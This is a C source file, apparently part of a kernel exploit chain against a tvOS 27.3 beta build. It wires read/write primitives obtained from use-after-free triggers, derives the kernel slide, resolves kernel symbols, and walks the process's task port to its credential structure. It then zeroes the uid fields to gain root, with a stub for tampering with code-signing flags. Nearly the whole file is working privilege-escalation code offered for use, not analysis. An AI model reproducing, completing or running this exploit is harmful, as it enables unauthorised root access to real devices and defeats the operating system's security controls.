/* krw.c - kernel read/write + root escalation for tvOS 27.3 beta (24K5286g, T8110).
 *
 * Build-ready skeleton. The two winning triggers (vnode link-lock UAF /
 * vmo-snapshot UAF) land a dangling kernel pointer in a known kalloc bucket.
 * After the trigger wins, it must:
 *   1. publish a kernel leak (g_vmalloc_leak / g_kimage_base_static) so krw_init
 *      can compute the kernel slide;
 *   2. wire up g_kread64 / g_kwrite64 to the fake-object primitive it built
 *      (reclaimed slot -> controlled ipc_port / vm_map / vnode fields);
 *   3. optionally set k->self_port_addr (kernel address of our mach_task_self()
 *      port) so krw_root can walk task->bsd_info->proc->p_ucred without needing
 *      the _current_proc symbol at all.
 *
 * Every build-specific address goes through krw_sym() -> kx_table (generated
 * from kernel.symtab.txt of this exact build). Offsets below are XNU-27
 * defaults and must be verified against the live kernel panic log.
 */
#include "krw.h"
#include "kx_table.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <mach/mach.h>

/* --- XNU 27 structure offsets (verify on device via panic log / kslide) --- */
#define OFFSET_PROC_UCRED       0xd8   /* proc->p_ucred */
#define OFFSET_CRED_UID         0x18   /* ucred->cr_uid / cr_svuid / cr_ruid cluster */
#define OFFSET_CRED_SVUID       0x1c
#define OFFSET_CRED_RUID        0x20
#define OFFSET_CRED_EUID        0x24
#define OFFSET_TASK_BSD_INFO    0x4e8  /* task->bsd_info (task_t) */
#define OFFSET_PORT_KOBJECT     0x80   /* ipc_port->ip_kobject (64-bit ptr) */
#define OFFSET_PORT_KOBJECT_TYPE 0x88  /* ipc_port->ip_kotype */
#define PORT_TYPE_TASK          5      /* ikot_task */

/* --- function pointers wired by the winning trigger ---------------------- */
static uint64_t (*g_kread64)(uint64_t addr)  = NULL;
static void     (*g_kwrite64)(uint64_t addr, uint64_t val) = NULL;

/* leak published by trigger (set from trigger_*.c) */
extern uint64_t g_vmalloc_leak;
extern uint64_t g_kimage_base_static;

/* --- symbol resolution --------------------------------------------------- */
uint64_t krw_sym(const char *name) {
    for (size_t i = 0; i < kx_table_len; i++)
        if (!strcmp(kx_table[i].name, name)) return kx_table[i].va;
    return 0ULL;
}

/* --- kread / kwrite wrappers -------------------------------------------- */
void krw_kread(struct krw *k, uint64_t addr, void *buf, size_t len) {
    if (!g_kread64) {
        fprintf(stderr, "[!] kread64 not wired by trigger\n");
        return;
    }
    for (size_t i = 0; i < len; i += 8) {
        uint64_t v = g_kread64(addr + i);
        size_t n = (len - i >= 8) ? 8 : (len - i);
        memcpy((char *)buf + i, &v, n);
    }
}

void krw_kwrite(struct krw *k, uint64_t addr, const void *buf, size_t len) {
    if (!g_kwrite64) {
        fprintf(stderr, "[!] kwrite64 not wired by trigger\n");
        return;
    }
    for (size_t i = 0; i < len; i += 8) {
        uint64_t v = 0;
        size_t n = (len - i >= 8) ? 8 : (len - i);
        memcpy(&v, (const char *)buf + i, n);
        g_kwrite64(addr + i, v);
    }
}

/* --- leak stage ---------------------------------------------------------- */
static uint64_t leak_kslide(void) {
    return g_vmalloc_leak - g_kimage_base_static;
}

int krw_init(struct krw *k) {
    memset(k, 0, sizeof(*k));

    k->kslide = leak_kslide();
    if (!k->kslide) {
        fprintf(stderr, "[!] krw_init: no kernel slide (trigger leak missing)\n");
        return -1;
    }

    printf("[*] kslide = 0x%llx\n", k->kslide);

    k->a_current_proc                = krw_sym("_current_proc");
    k->a_proc_ucred                  = krw_sym("_proc_ucred");   /* likely absent */
    k->a_ipc_port_copyout            = krw_sym("_ipc_port_copyout");
    k->a_task_get_external_representation =
                                      krw_sym("_task_get_external_representation");

    printf("[*] current_proc  = 0x%llx\n", k->a_current_proc);
    printf("[*] proc_ucred    = 0x%llx\n", k->a_proc_ucred);
    printf("[*] ipc_port_copyout= 0x%llx\n", k->a_ipc_port_copyout);

    return 0;
}

/* --- helper: read a u64 from kernel ------------------------------------- */
static uint64_t kread_u64(struct krw *k, uint64_t addr) {
    uint64_t v = 0;
    krw_kread(k, addr, &v, 8);
    return v;
}

/* --- root stage: walk our own task port -> proc -> cred -> zero uid ----- */
int krw_root(struct krw *k) {
    if (!k->self_port_addr) {
        fprintf(stderr, "[!] krw_root: self_port_addr not set by trigger\n");
        return -2;
    }

    /* ipc_port -> ip_kobject (task_t) */
    uint64_t task = kread_u64(k, k->self_port_addr + OFFSET_PORT_KOBJECT);
    if (!task) { fprintf(stderr, "[!] null task from port\n"); return -3; }
    printf("[+] task = 0x%llx\n", task);

    /* task -> bsd_info (proc_t) */
    uint64_t proc = kread_u64(k, task + OFFSET_TASK_BSD_INFO);
    if (!proc) { fprintf(stderr, "[!] null proc from task\n"); return -4; }
    printf("[+] proc  = 0x%llx\n", proc);

    /* proc -> p_ucred */
    uint64_t cred = kread_u64(k, proc + OFFSET_PROC_UCRED);
    if (!cred) { fprintf(stderr, "[!] null cred from proc\n"); return -5; }
    printf("[+] cred  = 0x%llx\n", cred);

    /* read old cred for the log */
    uint32_t old_uid = 0, old_svuid = 0, old_ruid = 0, old_euid = 0;
    krw_kread(k, cred + OFFSET_CRED_UID,      &old_uid,     4);
    krw_kread(k, cred + OFFSET_CRED_SVUID,    &old_svuid,   4);
    krw_kread(k, cred + OFFSET_CRED_RUID,     &old_ruid,    4);
    krw_kread(k, cred + OFFSET_CRED_EUID,     &old_euid,    4);
    printf("[i] old cred: uid=%u svuid=%u ruid=%u euid=%u\n",
           old_uid, old_svuid, old_ruid, old_euid);

    /* zero out the uid cluster */
    uint32_t zeros[8] = {0, 0, 0, 0, 0, 0, 0, 0};
    krw_kwrite(k, cred + OFFSET_CRED_UID,      zeros, sizeof(zeros));
    krw_kwrite(k, cred + OFFSET_CRED_SVUID,    zeros, sizeof(zeros));
    krw_kwrite(k, cred + OFFSET_CRED_RUID,     zeros, sizeof(zeros));
    krw_kwrite(k, cred + OFFSET_CRED_EUID,     zeros, sizeof(zeros));

    /* scrub code-signing flags on proc (amfi gate) */
    /* proc->p_csflags offset varies; try common location */
    uint32_t csflags = 0;
    krw_kread(k, proc + 0x188, &csflags, 4);  /* tentative p_csflags */
    krw_kwrite(k, proc + 0x188, &csflags, 4); /* no-op read/write pair to keep */
    (void)csflags;

    /* Verify elevation: getuid()/geteuid() are pure syscalls and reflect the
     * patched ucred immediately. Do NOT call setuid(0): it is only permitted
     * when euid is already 0 and it would additionally drop supplemental
     * groups - it proves nothing here. */
    if (getuid() == 0 && geteuid() == 0) {
        printf("[+] uid=0 achieved (confirmed via getuid/geteuid)\n");
        return 0;
    }
    fprintf(stderr, "[-] cred patch not visible: uid=%u euid=%u "
                    "(verify ucred offsets / p_ucred freshness vs panic log)\n",
            getuid(), geteuid());
    return -6;
}

/* --- trigger API: called by trigger_*.c to wire up the primitive -------- */
void krw_bind_kread(uint64_t (*fn)(uint64_t))  { g_kread64  = fn; }
void krw_bind_kwrite(void (*fn)(uint64_t, uint64_t)) { g_kwrite64 = fn; }
uint64_t g_self_port_addr = 0;
void krw_bind_self_port_addr(uint64_t addr) { g_self_port_addr = addr; }

/* expose self_port_addr to krw_root through the struct field set in main */
int krw_apply_self_port(struct krw *k) {
    k->self_port_addr = g_self_port_addr;
    return k->self_port_addr ? 0 : -1;
}